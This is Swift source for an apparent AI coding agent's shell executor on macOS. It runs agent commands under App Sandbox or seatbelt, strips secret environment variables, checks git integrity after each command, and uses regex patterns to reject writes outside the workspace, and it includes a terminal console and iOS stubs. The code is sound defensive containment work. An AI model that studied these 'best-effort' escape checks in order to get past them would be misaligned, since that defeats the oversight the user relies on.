                result = CommandResult(command: result.command, exitCode: result.exitCode == 0 ? 1 : result.exitCode, stdout: result.stdout,
                                       stderr: result.stderr + (result.stderr.isEmpty ? "" : "\n") + note, duration: result.duration)
            }
        }

        // Track working directory changes after successful cd/pushd/popd commands
        let firstToken = command.trimmingCharacters(in: .whitespaces).components(separatedBy: .whitespaces).first ?? ""
        if result.exitCode == 0 && (firstToken == "cd" || firstToken == "pushd" || firstToken == "popd") {
            await updateWorkingDirectory()
        }

        return result
    }

    /// Round 11: compares the workspace's git internals with the snapshot taken before the command and REPORTS (never repairs) what is new
    /// or changed. A finding marks the workspace "untrusted git state": git actions there ask until the user acknowledges.
    private static func checkGitIntegrity(root: String, before: GitIntegrity.Snapshot, since: Date, onOutput: OutputHandler?) async -> String {
        let (findings, complete) = await Task.detached(priority: .userInitiated) { () -> ([GitIntegrity.Finding], Bool) in
            let after = GitIntegrity.snapshot(root: root)
            return (GitIntegrity.scan(root: root, before: before, since: since, after: after), before.complete && after.complete)
        }.value
        if !findings.isEmpty {
            func rel(_ p: String) -> String { p.hasPrefix(root + "/") ? String(p.dropFirst(root.count + 1)) : p }
            GitIntegrity.markUntrusted(root: root, reason: findings.prefix(3).map { rel($0.path) + ": " + $0.reason }.joined(separator: "; "))
        }
        // Round 12: an incomplete walk is always said (once per workspace when nothing was found), not only alongside a finding.
        let note = GitIntegrity.report(findings, root: root, complete: complete || (!findings.isEmpty ? false : !GitIntegrity.firstIncompleteNote(root: root)))
        if !note.isEmpty { onOutput?(note, true) }
        return note
    }

    /// Process under App Sandbox only — **no nested seatbelt**.
    /// Nested `sandbox-exec` under App Sandbox frequently fails even for builtins.
    private func executeLocalSandbox(
        command: String,
        timeout: TimeInterval,
        seatbelt: Bool = false,
        agent: Bool = false,
        onOutput: OutputHandler?
    ) async throws -> CommandResult {
        // Hold security-scoped access for the workspace while the child runs
        let scoped = currentWorkingDirectory.startAccessingSecurityScopedResource()
        defer {
            if scoped { currentWorkingDirectory.stopAccessingSecurityScopedResource() }
        }
        if seatbelt && !WorkspaceSeatbelt.runsInAppSandbox {
            // Not App-Sandboxed (direct distribution): nothing else confines this child, so apply the profile.
            if let wrapped = WorkspaceSeatbelt.processArguments(workspaceRoot: Self.rootForProfile(workingDirectory), command: command) {
                onOutput?("[local sandbox: process confined by seatbelt]\n", false)
                return try await executeProcess(
                    executable: wrapped.executable,
                    arguments: wrapped.arguments,
                    currentDirectory: currentWorkingDirectory,
                    commandLabel: command,
                    timeout: timeout,
                    onOutput: onOutput
                )
            }
            let msg = "[BLOCKED] Local Sandbox needs /usr/bin/sandbox-exec, which is missing."
            onOutput?(msg + "\n", true)
            return CommandResult(command: command, exitCode: -1, stdout: "", stderr: msg, duration: 0)
        }
        onOutput?("[local sandbox: App Sandbox process (the app's own sandbox confines it; sandbox-exec cannot nest)]\n", false)
        return try await executeSandboxed(command: (agent ? WorkspaceSeatbelt.gitHardeningPrelude : "") + command, timeout: timeout, onOutput: onOutput)
    }

    /// Rewrite Application Scripts helper if an old/broken version is present.
    @MainActor
    static func tryUpgradeHelperInPlace() async {
        guard let url = helperScriptURL else { return }
        let exists = FileManager.default.fileExists(atPath: url.path)
        guard exists else { return }
        if isHelperInstalled { return } // already current
        do {
            // Once the user granted access to the folder, the sandbox lets us
            // keep writing there — so stale installs upgrade silently.
            try writeHelperScripts(into: url.deletingLastPathComponent())
            print("✅ [ShellExecutor] Upgraded helper in place to \(helperVersionMarker)")
        } catch {
            print("⚠️ [ShellExecutor] Could not auto-upgrade helper: \(error.localizedDescription)")
        }
    }

    /// Absolute paths that are safe to target outside the workspace (redirects, temps, devices).
    static func isAllowedOutsideWorkspaceTarget(_ path: String) -> Bool {
        let p = path
        if p == "/dev/null" || p.hasPrefix("/dev/null/") { return true }
        if p == "/dev/stdout" || p == "/dev/stderr" || p == "/dev/stdin" { return true }
        if p.hasPrefix("/dev/fd/") { return true }
        if p.hasPrefix("/tmp") || p.hasPrefix("/private/tmp") { return true }
        if p.hasPrefix("/var/folders") || p.hasPrefix("/private/var/folders") { return true }
        if p.hasPrefix("/var/tmp") || p.hasPrefix("/private/var/tmp") { return true }
        return false
    }

    /// Best-effort static rejection of obvious write escapes (>, tee, cp) to absolute paths outside workspace.
    static func detectWorkspaceEscape(command: String, workspace: String) -> String? {
        let ws = URL(fileURLWithPath: workspace).resolvingSymlinksInPath().path
        // Match redirects or common write tools targeting absolute paths
        let patterns = [
            #">\s*(/[^|&;]+)"#,
            #">>\s*(/[^|&;]+)"#,
            #"tee\s+(?:-a\s+)?(/[^|&;\s]+)"#,
            #"cp\s+[^\s]+\s+(/[^|&;\s]+)"#,
            #"mv\s+[^\s]+\s+(/[^|&;\s]+)"#
        ]
        for p in patterns {
            guard let re = try? NSRegularExpression(pattern: p, options: [.caseInsensitive]) else { continue }
            let range = NSRange(command.startIndex..., in: command)
            let matches = re.matches(in: command, options: [], range: range)
            for m in matches where m.numberOfRanges >= 2 {
                guard let r = Range(m.range(at: 1), in: command) else { continue }
                let target = String(command[r]).trimmingCharacters(in: .whitespaces)
                let resolved = URL(fileURLWithPath: target).resolvingSymlinksInPath().path
                // Allow harmless device nodes and system temp — blocking these
                // breaks idiomatic shell (`cmd 2>/dev/null`, `>/dev/stdout`, etc.).
                if Self.isAllowedOutsideWorkspaceTarget(resolved) { continue }
                if resolved != ws && !resolved.hasPrefix(ws + "/") {
                    return "Command targets path outside workspace: \(target)"
                }
            }
        }
        return nil
    }

    /// The workspace root the profile makes writable: the real path, never a subfolder the shell `cd`-ed into.
    static func rootForProfile(_ workspace: URL) -> String { WorkspaceSeatbelt.realPath(workspace.path) }

    /// Run `pwd` to capture the current working directory after a `cd` command
    private func updateWorkingDirectory() async {
        do {
            let pwdResult = try await executeLocalSandbox(command: "pwd", timeout: 5, onOutput: nil)
            if pwdResult.exitCode == 0 {
                let newDir = pwdResult.stdout.trimmingCharacters(in: .whitespacesAndNewlines)
                let resolvedNew = URL(fileURLWithPath: newDir).standardized.path
                let resolvedWorkspace = workingDirectory.standardized.path
                // Only accept pwd results within the workspace root to prevent directory escape
                if !resolvedNew.isEmpty,
                   FileManager.default.fileExists(atPath: resolvedNew),
                   resolvedNew == resolvedWorkspace || resolvedNew.hasPrefix(resolvedWorkspace + "/") {
                    currentWorkingDirectory = URL(fileURLWithPath: resolvedNew)
                    print("🛠️ [ShellExecutor] Working directory updated → \(resolvedNew)")
                } else if !newDir.isEmpty {
                    print("⚠️ [ShellExecutor] pwd returned path outside workspace, ignoring: \(newDir)")
                }
            }
        } catch {
            // Silently ignore — pwd failure doesn't affect the main command
        }
    }

    /// Execute a command outside the sandbox using NSUserUnixTask (streams when onOutput is set).
    private func executeUnsandboxed(
        command: String,
        displayCommand: String? = nil,
        timeout: TimeInterval,
        onOutput: OutputHandler? = nil
    ) async throws -> CommandResult {
        guard let scriptURL = Self.helperScriptURL,
              FileManager.default.fileExists(atPath: scriptURL.path) else {
            throw HelperNotInstalledError()
        }

        let task: NSUserUnixTask
        do { task = try NSUserUnixTask(url: scriptURL) } catch { throw HelperNotInstalledError() }

        let outPipe = Pipe()
        let errPipe = Pipe()
        task.standardOutput = outPipe.fileHandleForWriting
        task.standardError = errPipe.fileHandleForWriting

        let startTime = Date()
        let workDir = currentWorkingDirectory.path

        let stdoutBox = StreamBox()
        let stderrBox = StreamBox()
        let outCarry = Self.attachStreamingReader(outPipe.fileHandleForReading, isStderr: false, box: stdoutBox, onOutput: onOutput)
        let errCarry = Self.attachStreamingReader(errPipe.fileHandleForReading, isStderr: true, box: stderrBox, onOutput: onOutput)

        // Execute with timeout using TaskGroup
        let result: CommandResult = try await withThrowingTaskGroup(of: CommandResult.self) { group in
            // Main execution task
            group.addTask {
                try await withCheckedThrowingContinuation { continuation in
                    task.execute(withArguments: [workDir, command]) { error in
                        // Close write ends so reads complete
                        outPipe.fileHandleForWriting.closeFile()
                        errPipe.fileHandleForWriting.closeFile()
                        // Drain any remaining buffered data
                        outPipe.fileHandleForReading.readabilityHandler = nil
                        errPipe.fileHandleForReading.readabilityHandler = nil
                        // Round 15: the tail is decoded with the stream's carried bytes (a character split across the last read is not lost).
                        let outTail = ((try? outPipe.fileHandleForReading.readToEnd()).map { outCarry.feed($0) } ?? "") + outCarry.flush()
                        if !outTail.isEmpty { stdoutBox.append(outTail); onOutput?(outTail, false) }
                        let errTail = ((try? errPipe.fileHandleForReading.readToEnd()).map { errCarry.feed($0) } ?? "") + errCarry.flush()
                        if !errTail.isEmpty { stderrBox.append(errTail); onOutput?(errTail, true) }

                        let stdout = stdoutBox.text
                        let stderr = stderrBox.text
                        let duration = Date().timeIntervalSince(startTime)

                        // Extract exit code from error if present
                        var exitCode: Int32 = 0
                        if let nsError = error as? NSError {
                            if nsError.domain == NSPOSIXErrorDomain {
                                exitCode = Int32(nsError.code)
                            } else {
                                continuation.resume(throwing: nsError)
                                return
                            }
                        }

                        let truncatedStdout = Self.truncateOutput(stdout)
                        continuation.resume(returning: CommandResult(
                            command: displayCommand ?? command,
                            exitCode: exitCode,
                            stdout: truncatedStdout,
                            stderr: stderr,
                            duration: duration
                        ))
                    }
                }
            }

            // Timeout task
            group.addTask {
                try await Task.sleep(nanoseconds: UInt64(timeout * 1_000_000_000))
                throw NSError(
                    domain: "ShellExecutor",
                    code: -1,
                    userInfo: [NSLocalizedDescriptionKey: "Command timed out after \(Int(timeout)) seconds"]
                )
            }

            let firstResult = try await group.next()!
            group.cancelAll()
            return firstResult
        }

        return result
    }

    /// Execute a command inside the App Sandbox using Process (streams + cancelable).
    private func executeSandboxed(
        command: String,
        timeout: TimeInterval,
        onOutput: OutputHandler? = nil
    ) async throws -> CommandResult {
        // Login shell so ~/.zprofile (where `brew shellenv` usually lives) is sourced.
        try await executeProcess(
            executable: URL(fileURLWithPath: "/bin/zsh"),
            arguments: ["-lc", command],
            currentDirectory: currentWorkingDirectory,
            commandLabel: command,
            timeout: timeout,
            onOutput: onOutput
        )
    }

    /// PATH for in-sandbox child processes. A GUI app launched from Finder
    /// inherits only `/usr/bin:/bin:/usr/sbin:/sbin`, so Homebrew, Xcode CLT and
    /// user toolchains are invisible unless we add them. Mirrors what
    /// `path_helper` (via /etc/paths + /etc/paths.d) and `brew shellenv` do.
    static func hostAwarePATH(base: String? = nil) -> String {
        var entries: [String] = []
        func add(_ p: String) {
            guard !p.isEmpty, !entries.contains(p) else { return }
            entries.append(p)
        }
        let home = FileManager.default.homeDirectoryForCurrentUser.path
        // Tool prefixes first so they win over /usr/bin (same as brew shellenv).
        for p in ["/opt/homebrew/bin", "/opt/homebrew/sbin", "/usr/local/bin", "/usr/local/sbin",
                  "\(home)/.local/bin", "\(home)/.cargo/bin", "\(home)/go/bin", "\(home)/.bun/bin"]
            where FileManager.default.fileExists(atPath: p) {
            add(p)
        }
        // System defaults as path_helper assembles them.
        var systemPaths: [String] = []
        if let paths = try? String(contentsOfFile: "/etc/paths", encoding: .utf8) {
            systemPaths += paths.split(separator: "\n").map(String.init)
        }
        if let extra = try? FileManager.default.contentsOfDirectory(atPath: "/etc/paths.d") {
            for f in extra.sorted() {
                if let s = try? String(contentsOfFile: "/etc/paths.d/\(f)", encoding: .utf8) {
                    systemPaths += s.split(separator: "\n").map(String.init)
                }
            }
        }
        for p in systemPaths { add(p.trimmingCharacters(in: .whitespaces)) }
        for p in (base ?? ProcessInfo.processInfo.environment["PATH"] ?? "").split(separator: ":") {
            add(String(p))
        }
        for p in ["/usr/bin", "/bin", "/usr/sbin", "/sbin"] { add(p) }
        return entries.joined(separator: ":")
    }

    /// Shared Process runner (plain zsh or sandbox-exec + zsh).
    private func executeProcess(
        executable: URL,
        arguments: [String],
        currentDirectory: URL,
        commandLabel: String,
        timeout: TimeInterval,
        onOutput: OutputHandler? = nil
    ) async throws -> CommandResult {
        let startTime = Date()

        let process = Process()
        process.executableURL = executable
        process.arguments = arguments
        process.currentDirectoryURL = currentDirectory

        // Sanitize environment — strip secrets from child
        var env = ProcessInfo.processInfo.environment
        for key in Array(env.keys) where WorkspaceSeatbelt.isSecretEnvName(key) { env.removeValue(forKey: key) }
        // Hint for tools that honor workspace root
        env["ARI_WORKSPACE"] = workingDirectory.path
        env["ARI_SANDBOX"] = "1"
        env["PATH"] = Self.hostAwarePATH(base: env["PATH"])
        if env["TERM"] == nil { env["TERM"] = "xterm-256color" }
        if env["LANG"] == nil { env["LANG"] = "en_US.UTF-8" }
        process.environment = env

        let stdoutPipe = Pipe()
        let stderrPipe = Pipe()
        process.standardOutput = stdoutPipe
        process.standardError = stderrPipe

        let stdoutBox = StreamBox()
        let stderrBox = StreamBox()
        let kill: @Sendable () -> Void = { [weak process] in if process?.isRunning == true { process?.terminate() } }
        Self.attachStreamingReader(stdoutPipe.fileHandleForReading, isStderr: false, box: stdoutBox, onOutput: onOutput, onHardLimit: kill)
        Self.attachStreamingReader(stderrPipe.fileHandleForReading, isStderr: true, box: stderrBox, onOutput: onOutput, onHardLimit: kill)

        activeProcess = process
        defer { activeProcess = nil }

        try process.run()

        // Wait for exit on a background thread; race timeout + cancel.
        var timedOut = false
        try await withThrowingTaskGroup(of: Bool.self) { group in
            group.addTask {
                await withCheckedContinuation { (cont: CheckedContinuation<Void, Never>) in
                    DispatchQueue.global(qos: .userInitiated).async {
                        process.waitUntilExit()
                        cont.resume()
                    }
                }
                return false
            }
            group.addTask {
                try await Task.sleep(nanoseconds: UInt64(timeout * 1_000_000_000))
                if process.isRunning {
                    process.terminate()
                    return true
                }
                return false
            }
            group.addTask {
                while process.isRunning {
                    if self.cancelRequested {
                        process.terminate()
                        return false
                    }
                    try await Task.sleep(nanoseconds: 100_000_000)
                }
                return false
            }
            if let first = try await group.next(), first {
                timedOut = true
            }
            if process.isRunning {
                process.waitUntilExit()
            }
            group.cancelAll()
        }

        stdoutPipe.fileHandleForReading.readabilityHandler = nil
        stderrPipe.fileHandleForReading.readabilityHandler = nil

        let stdout = stdoutBox.text
        var stderr = stderrBox.text
        let duration = Date().timeIntervalSince(startTime)

        if cancelRequested {
            stderr += (stderr.isEmpty ? "" : "\n") + "[cancelled by user]"
        }
        if timedOut {
            stderr += (stderr.isEmpty ? "" : "\n") + "[timed out after \(Int(timeout))s]"
            onOutput?("\n[timed out after \(Int(timeout))s]\n", true)
        }

        // The seatbelt lets a shell command read and commit a repository but not create `.git` or write `.git/config` or
        // hooks (`git init`, `git clone`, `git remote add`, `git config`, `git worktree add`, `git submodule add`).
        if Self.isGitSandboxDenial(stderr: stderr, command: commandLabel), await MainActor.run(body: { !CodeSessionSandboxPolicy.allowsShellHelper }) {
            stderr += "\n\n[Hint: the Local Sandbox does not let shell commands create .git or write .git/config, hooks or .gitmodules, so git init, clone, remote, config, worktree and submodule cannot run here. git status, diff, log, add, commit and checkout work in the shell and as git_* tools. Ask the user to run the others in the Terminal tab (their own shell), or switch to Extended.]"
        }

        if stderr.contains("App Sandbox") || stderr.contains("sandbox") {
            let allowHelper = await MainActor.run { CodeSessionSandboxPolicy.allowsShellHelper }
            if allowHelper && !Self.isHelperInstalled {
                stderr += "\n\n[Hint: Enable Extended sandbox mode and Setup Shell Access for full host CLI tools — or use built-in git_* / file tools / Xcode MCP.]"
            } else if !allowHelper {
                stderr += "\n\n[Hint: Local Sandbox is active. Prefer built-in tools (read_file, git_*, LSP) or Xcode MCP. Switch to Extended only if you need unrestricted host shell.]"
            }
        }

        return CommandResult(
            command: commandLabel,
            exitCode: timedOut ? 124 : process.terminationStatus,
            stdout: Self.truncateOutput(stdout),
            stderr: stderr,
            duration: duration
        )
    }

    /// Thread-safe accumulator for streamed pipe data. Bounded: `cat /dev/zero` or `grep -r . /` produces hundreds of
    /// MB a second, and an unbounded string killed the app before the 30 s timeout. Keeps the first and the last
    /// part of the output, says how much was left out, and counts everything for the hard limit.
    private final class StreamBox: @unchecked Sendable {
        static let headCap = 200_000
        static let tailCap = 200_000
        /// Bytes after which the child is killed (Process path) and nothing more is forwarded to the UI.
        static let hardLimit = 64 * 1024 * 1024
        static let uiLimit = 1_000_000

        private let lock = NSLock()
        private var head = ""
        private var tail = ""
        private var headBytes = 0
        private var omitted = 0
        private(set) var totalBytes = 0

        var text: String {
            lock.lock(); defer { lock.unlock() }
            guard omitted > 0 else { return head + tail }
            return head + "\n... [\(omitted) bytes of output omitted] ...\n" + tail
        }
        var overHardLimit: Bool { lock.lock(); defer { lock.unlock() }; return totalBytes > Self.hardLimit }
        var withinUILimit: Bool { lock.lock(); defer { lock.unlock() }; return totalBytes <= Self.uiLimit }

        func append(_ s: String) {
            lock.lock(); defer { lock.unlock() }
            let bytes = s.utf8.count
            totalBytes += bytes
            if totalBytes > Self.hardLimit * 2 { omitted += bytes; return }   // draining only
            var rest = Substring(s)
            if headBytes < Self.headCap {
                let room = Self.headCap - headBytes
                let piece = rest.prefix(room)
                head += piece; headBytes += piece.utf8.count
                rest = rest.dropFirst(piece.count)
            }
            guard !rest.isEmpty else { return }
            tail += rest
            if tail.utf8.count > Self.tailCap * 2 {
                let keep = String(tail.suffix(Self.tailCap))
                omitted += tail.utf8.count - keep.utf8.count
                tail = keep
            }
        }
    }

    @discardableResult
    private static func attachStreamingReader(
        _ handle: FileHandle,
        isStderr: Bool,
        box: StreamBox,
        onOutput: OutputHandler?,
        onHardLimit: (@Sendable () -> Void)? = nil
    ) -> Utf8Carry {
        let carry = Utf8Carry()
        handle.readabilityHandler = { h in
            let data = h.availableData
            if data.isEmpty {
                h.readabilityHandler = nil
                let rest = carry.flush()
                if !rest.isEmpty {
                    box.append(rest)
                    if box.withinUILimit { onOutput?(rest, isStderr) }
                }
                return
            }
            let chunk = carry.feed(data)
            guard !chunk.isEmpty else { return }
            box.append(chunk)
            if box.withinUILimit { onOutput?(chunk, isStderr) }
            if box.overHardLimit { onHardLimit?() }
        }
        return carry
    }
}

// MARK: - Live Terminal console (macOS)

/// Live terminal log for agent `run_command` and user-typed shell input.
/// Use `shared` for agent tools; create additional instances for multi-session UI.
@MainActor
final class TerminalConsole: ObservableObject {
    static let shared = TerminalConsole(isShared: true)

    enum LineKind {
        case command
        case stdout
        case stderr
        case system
    }

    struct Line: Identifiable, Equatable {
        let id: UUID
        let text: String
        let kind: LineKind
        let timestamp: Date

        init(text: String, kind: LineKind) {
            self.id = UUID()
            self.text = text
            self.kind = kind
            self.timestamp = Date()
        }
    }

    @Published private(set) var lines: [Line] = []
    @Published private(set) var isRunning: Bool = false
    @Published private(set) var currentCommand: String?
    @Published var workingDirectoryDisplay: String = ""
    /// Bound to the input field in the Terminal sidebar.
    @Published var draftInput: String = ""
    /// User command history (newest last); arrow-up/down in the sidebar walks this.
    @Published private(set) var commandHistory: [String] = []
    /// Index into commandHistory while browsing; nil when not browsing.
    var historyBrowseIndex: Int?

    private let maxLines = 4_000
    private let maxHistory = 200
    private let historyKey: String
    private var activeExecutor: ShellExecutor?
    let sessionID: UUID

    static let activityNotification = Notification.Name("ariTerminalActivity")

    convenience init() {
        self.init(isShared: false)
    }

    init(isShared: Bool) {
        self.sessionID = isShared ? UUID(uuidString: "00000000-0000-0000-0000-000000000001")! : UUID()
        self.historyKey = isShared
            ? "Ari.TerminalConsole.CommandHistory"
            : "Ari.TerminalConsole.CommandHistory.\(sessionID.uuidString)"
        commandHistory = UserDefaults.standard.stringArray(forKey: historyKey) ?? []
    }

    func clear() {
        lines.removeAll()
    }

    /// Persist a successfully submitted user command.
    func rememberUserCommand(_ command: String) {
        let trimmed = command.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !trimmed.isEmpty else { return }
        if commandHistory.last == trimmed { return }
        commandHistory.append(trimmed)
        if commandHistory.count > maxHistory {
            commandHistory.removeFirst(commandHistory.count - maxHistory)
        }
        UserDefaults.standard.set(commandHistory, forKey: historyKey)
        historyBrowseIndex = nil
    }

    /// Walk history: direction -1 = older (↑), +1 = newer (↓). Returns draft string.
    func historyStep(_ direction: Int) -> String {
        guard !commandHistory.isEmpty else { return draftInput }
        if historyBrowseIndex == nil {
            if direction < 0 {
                historyBrowseIndex = commandHistory.count - 1
            } else {
                return draftInput
            }
        } else {
            let next = (historyBrowseIndex ?? 0) + direction
            if next < 0 {
                historyBrowseIndex = 0
            } else if next >= commandHistory.count {
                historyBrowseIndex = nil
                return ""
            } else {
                historyBrowseIndex = next
            }
        }
        if let i = historyBrowseIndex, commandHistory.indices.contains(i) {
            return commandHistory[i]
        }
        return ""
    }

    func appendSystem(_ text: String) {
        append(text, kind: .system)
    }

    func beginCommand(_ command: String, cwd: String, executor: ShellExecutor?) {
        isRunning = true
        currentCommand = command
        workingDirectoryDisplay = cwd
        activeExecutor = executor
        append("$ \(command)", kind: .command)
        NotificationCenter.default.post(name: Self.activityNotification, object: nil)
    }

    func appendStream(_ chunk: String, isStderr: Bool) {
        guard !chunk.isEmpty else { return }
        // Coalesce into the last line of the same kind when possible for performance
        if let last = lines.last,
           last.kind == (isStderr ? .stderr : .stdout),
           !chunk.contains("\n") || !last.text.contains("\n") {
            // Just append a new line chunk — simpler than mutating (struct)
            append(chunk, kind: isStderr ? .stderr : .stdout)
        } else {
            append(chunk, kind: isStderr ? .stderr : .stdout)
        }
    }

    func finishCommand(exitCode: Int32, duration: TimeInterval) {
        let status = exitCode == 0
            ? "exit 0 · \(String(format: "%.2fs", duration))"
            : "exit \(exitCode) · \(String(format: "%.2fs", duration))"
        append(status, kind: .system)
        isRunning = false
        currentCommand = nil
        activeExecutor = nil
        NotificationCenter.default.post(name: Self.activityNotification, object: nil)
    }

    func cancelRunning() {
        activeExecutor?.cancelCurrentCommand()
        append("[stop requested]", kind: .system)
    }

    private func append(_ text: String, kind: LineKind) {
        lines.append(Line(text: text, kind: kind))
        if lines.count > maxLines {
            lines.removeFirst(lines.count - maxLines)
        }
    }

    /// Render full buffer as a single string (for copy).
    var plainTextTranscript: String {
        lines.map { line in
            switch line.kind {
            case .command: return line.text
            case .stderr: return line.text
            case .stdout: return line.text
            case .system: return "# \(line.text)"
            }
        }.joined()
    }
}

#else

// MARK: - iOS Stub
//
// iOS doesn't expose Process / NSUserUnixTask, so shell execution is impossible.
// We provide a full-surface stub that matches the macOS API so CodeSessionManager
// (which is shared across platforms) compiles cleanly. Every execution method
// throws ShellNotAvailableError; the read-only whitelist/dangerous methods return
// sensible empty values so the security UI on iOS renders an "unavailable" state.

class ShellExecutor {
    struct CommandResult {
        let command: String
        let exitCode: Int32
        let stdout: String
        let stderr: String
        let duration: TimeInterval
    }

    struct NeedsApprovalError: LocalizedError {
        let command: String
        let binaryName: String
        var errorDescription: String? {
            "Command '\(binaryName)' requires approval before execution"
        }
    }

    struct HelperNotInstalledError: LocalizedError {
        var errorDescription: String? { "Shell helper not available on iOS" }
    }

    struct ShellNotAvailableError: LocalizedError {
        let toolName: String
        var errorDescription: String? {
            "Shell execution is not available on iOS. The tool '\(toolName)' requires macOS. File I/O and read-only git tools still work."
        }
    }

    // Storage shape mirrors the macOS class so persisted UserDefaults values
    // don't surprise the user if they switch devices.
    private static let whitelistKey = "Ari.ShellExecutor.whitelist"
    private static let dangerousKey = "Ari.ShellExecutor.dangerousCommands"

    static let defaultWhitelist: Set<String> = []
    static let defaultDangerousCommands: Set<String> = []

    var whitelistedCommands: Set<String> = []
    var dangerousCommands: Set<String> = []
    var workingDirectory: URL
    var currentWorkingDirectory: URL

    static let helperVersionMarker = "Ari Shell Helper v4"
    static var isHelperInstalled: Bool { false }
    static var isTerminalHelperInstalled: Bool { false }
    static var terminalHelperScriptURL: URL? { nil }
    static var helperNeedsUpgrade: Bool { false }
    /// Present on macOS for Application Scripts / NSUserUnixTask; always nil on iOS.
    static var applicationScriptsDirectory: URL? { nil }
    static var helperScriptURL: URL? { nil }
    static func installHelper() async throws {
        throw ShellNotAvailableError(toolName: "install_helper")
    }

    static func isHardBlocked(_ command: String) -> String? {
        return "Shell execution is not available on iOS."
    }

    init(workingDirectory: URL) {
        self.workingDirectory = workingDirectory
        self.currentWorkingDirectory = workingDirectory
    }

    func isSafeReadOnlyCommand(_ command: String) -> Bool { false }

    func needsApproval(_ command: String) -> Bool {
        // Everything needs "approval" because nothing can run anyway.
        return true
    }

    func whitelistCommand(_ binary: String) {
        whitelistedCommands.insert(binary)
    }

    func cancelCurrentCommand() {}

    typealias OutputHandler = @Sendable (String, _ isStderr: Bool) -> Void

    func execute(
        command: String,
        timeout: TimeInterval = 30,
        skipApproval: Bool = false,
        onOutput: OutputHandler? = nil
    ) async throws -> CommandResult {
        throw ShellNotAvailableError(toolName: command)
    }
}

// MARK: - TerminalConsole iOS stub
//
// Shared CodeSession sidebar models reference TerminalConsole. On iOS there is
// no live shell UI; this stub keeps the type graph compiling.

@MainActor
final class TerminalConsole: ObservableObject {
    static let shared = TerminalConsole(isShared: true)

    enum LineKind {
        case command, stdout, stderr, system
    }

    struct Line: Identifiable, Equatable {
        let id = UUID()
        let text: String
        let kind: LineKind
        let timestamp = Date()
        init(text: String, kind: LineKind) {
            self.text = text
            self.kind = kind
        }
    }

    @Published private(set) var lines: [Line] = []
    @Published private(set) var isRunning: Bool = false
    @Published private(set) var currentCommand: String?
    @Published var workingDirectoryDisplay: String = ""
    @Published var draftInput: String = ""
    @Published private(set) var commandHistory: [String] = []
    var historyBrowseIndex: Int?
    let sessionID: UUID
    static let activityNotification = Notification.Name("ariTerminalActivity")

    convenience init() { self.init(isShared: false) }

    init(isShared: Bool) {
        self.sessionID = isShared
            ? UUID(uuidString: "00000000-0000-0000-0000-000000000001")!
            : UUID()
    }

    func clear() { lines.removeAll() }
    func rememberUserCommand(_ command: String) {}
    func historyStep(_ direction: Int) -> String { draftInput }
    var plainTextTranscript: String { "" }
    func beginCommand(_ command: String, cwd: String, executor: ShellExecutor?) {
        isRunning = true
        currentCommand = command
    }
    func appendStream(_ chunk: String, isStderr: Bool) {}
    func appendSystem(_ text: String) {
        lines.append(Line(text: text, kind: .system))
    }
    func finishCommand(exitCode: Int32, duration: TimeInterval) {
        isRunning = false
        currentCommand = nil
    }
    func cancelRunning() {
        isRunning = false
        currentCommand = nil
    }
}

#endif
